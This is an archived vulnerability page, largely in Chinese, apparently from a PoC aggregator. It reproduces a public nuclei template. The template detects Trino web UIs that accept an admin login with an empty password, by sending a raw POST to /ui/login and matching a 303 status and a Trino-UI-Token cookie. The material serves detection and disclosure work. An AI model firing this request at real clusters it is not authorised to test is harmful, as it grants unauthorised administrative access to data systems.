---
title: 'cluster-trino-admin-login: Cluster Overview Trino - Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cluster Overview Trino
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cluster-trino-admin-login.yaml
biupoc_url: https://poc.biu.life/ti/uP-0sYvOA8ujv12v-tFBRsyODoBn7IC_muVgyJrFKExbF6eQUnp36a09xXfJAf3BUtM1MKOO18gFqzwX4lmDLRUmCZ35zaUTrH-glAc
references:
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://t3rry1ng.com/blog/nuclei-poc-2025-11-28
- https://cve.imfht.com/poc_detail/4d1c531ca11484e2ba607e75d84b8468b53a3f44
- https://trino.io/docs/current/admin/web-interface.html
- https://docs.arenadata.io/en/ADH/current/how-to/trino/trino-ui.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cluster-trino-admin-login.yaml
---

# cluster-trino-admin-login: Cluster Overview Trino - Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uP-0sYvOA8ujv12v-tFBRsyODoBn7IC_muVgyJrFKExbF6eQUnp36a09xXfJAf3BUtM1MKOO18gFqzwX4lmDLRUmCZ35zaUTrH-glAc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cluster Overview Trino
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

The /ui/login endpoint accepted a POST request with username=admin and an empty password, which resulted in a successful login. This indicated improper authentication validation or a default/admin account misconfiguration.

## PoC

```yaml
id: cluster-trino-admin-login

info:
  name: Cluster Overview Trino - Admin Login
  author: DhiyaneshDK
  severity: high
  description: |
    The /ui/login endpoint accepted a POST request with username=admin and an empty password, which resulted in a successful login. This indicated improper authentication validation or a default/admin account misconfiguration.
  metadata:
    verified: true
    max-request: 1
  tags: vuln,misconfig,dashboard,cluster,trino

variables:
  username: admin

http:
  - raw:
      - |
        POST /ui/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password=&redirectPath=

    matchers-condition: and
    matchers:
      - type: word
        part: set_cookie
        words:
          - "Trino-UI-Token"

      - type: status
        status:
          - 303
# digest: 4a0a00473045022100ffad0cde31b715a6391968c6aa5f021d0553139dac00288c1893c4bff888d517022044dc92f3f8e6286a807f797513a52ebada6bb4d1f60651340acc9fcd4e916364:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cluster-trino-admin-login-cluster-overview-trino-admin-login.yaml`](../../pocs/2025/2025_cluster-trino-admin-login-cluster-overview-trino-admin-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://t3rry1ng.com/blog/nuclei-poc-2025-11-28
- https://cve.imfht.com/poc_detail/4d1c531ca11484e2ba607e75d84b8468b53a3f44
- https://trino.io/docs/current/admin/web-interface.html
- https://docs.arenadata.io/en/ADH/current/how-to/trino/trino-ui.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cluster-trino-admin-login.yaml
